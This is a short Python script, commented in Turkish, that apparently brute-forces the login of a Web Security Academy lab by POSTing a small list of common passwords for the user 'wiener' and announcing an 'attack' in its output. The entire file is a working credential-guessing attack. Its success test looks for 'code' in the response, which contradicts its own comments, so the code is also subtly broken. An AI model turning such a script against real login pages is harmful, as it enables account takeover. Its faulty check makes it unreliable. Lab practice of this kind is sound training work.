import requests

# 1. AYARLAR
url = "https://0a5500f0046c40ba810abb5500580070.web-security-academy.net/login"
kullanici_adi = "wiener"  # Lablarda genelde bu kullanıcıyı verirler
sifre_listesi = ["123456", "password", "peter", "admin123", "secret"]  # Denenecek şifreler

# 2. DÖNGÜYÜ BAŞLAT
print("Saldırı başlıyor...")

for denenen_sifre in sifre_listesi:

    # Payload'ı hazırla (Forma yazılacaklar)
    payload = {
        "username": kullanici_adi,
        "password": denenen_sifre
    }

    # İsteği gönder (POST)
    r = requests.post(url, data=payload)

    # 3. KONTROL ET (Başarılı mı?)
    # Eğer giriş başarılıysa sayfada genelde "Log out" yazısı çıkar
    # Veya başarısızsa "Invalid username" yazar.

    if "code" in r.text:
        print(f"✅ ŞİFRE BULUNDU: {denenen_sifre}")
        break  # Şifreyi bulduk, döngüyü durdur.
    else:
        print(f"❌ Hatalı: {denenen_sifre}")

print("İşlem bitti.")